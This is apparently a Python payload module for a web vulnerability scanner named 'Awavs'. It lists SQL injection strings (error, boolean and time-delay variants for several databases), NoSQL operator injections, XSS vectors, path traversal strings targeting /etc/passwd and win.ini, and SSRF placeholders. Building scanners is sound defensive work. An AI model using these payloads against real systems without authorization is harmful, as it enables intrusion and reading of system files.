import uuid

# A centralized and organized structure for all scanner payloads.
PAYLOADS = {
    # Payloads designed to trigger a database error message.
    "sqli_error": [
        "'", 
        "\"", 
        "`", 
        "');", 
        "--", 
        " OR 1=1 --", 
        "' OR '1'='1"
    ],

    # Payloads for boolean-based blind SQLi detection.
    "sqli_boolean": [
        {"true": "' OR 1=1--", "false": "' OR 1=2--"},
        {"true": " OR 1=1--", "false": " OR 1=2--"},
        {"true": "') OR ('1'='1", "false": "') OR ('1'='2"}
    ],

    # Payloads designed to cause a time delay if the query is executed.
    "sqli_time": [
        "'; SELECT PG_SLEEP(10)--",                # PostgreSQL
        "' AND (SELECT 1 FROM (SELECT(SLEEP(10)))a)--", # MySQL/MariaDB
        "' OR BENCHMARK(20000000,MD5('1'))--",     # MySQL (CPU intensive alternative)
        "'; WAITFOR DELAY '0:0:10'--",             # SQL Server
        "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',10);--" # Oracle
    ],
    
    # Payloads for NoSQL Injection, often targeting operators
    "nosql_injection": [
        {"$ne": "1"},
        {"$gt": ""},
        "[$ne]",
        "[$gt]",
        "'; return true; //",
        "true",
        "1"
    ],

    # A variety of contexts to test for reflected Cross-Site Scripting.
    "xss": [
        "<script>alert('AwavsXSS')</script>",
        "<img src=x onerror=alert('AwavsXSS')>",
        "<svg/onload=alert('AwavsXSS')//>",
        "\" onmouseover=alert('AwavsXSS') \"",
        "' onmouseover=alert('AwavsXSS') '",
        "javascript:alert('AwavsXSS')",
        "<details/open/ontoggle=alert('AwavsXSS')>"
    ],

    # Payloads for testing path traversal vulnerabilities.
    "path_traversal": [
        "../../../../etc/passwd",
        "..\\..\\..\\..\\windows\\win.ini",
        "/etc/hosts"
    ],
    
    # Placeholder for OOB SSRF payloads. {oob_url} is replaced dynamically by the scanner.
    "ssrf": [
        "http://{oob_url}",
        "https://{oob_url}"
    ]
}

def generate_stored_xss_probe() -> str:
    """
    Generates a unique, non-executable probe for detecting Stored XSS.
    The probe is designed to be easily searchable in HTML content and is
    unlikely to be sanitized by basic filters.
    """
    # Using a simple but unique format that is unlikely to be escaped
    return f"AWAVS_STORED_XSS_PROBE_{uuid.uuid4().hex}"
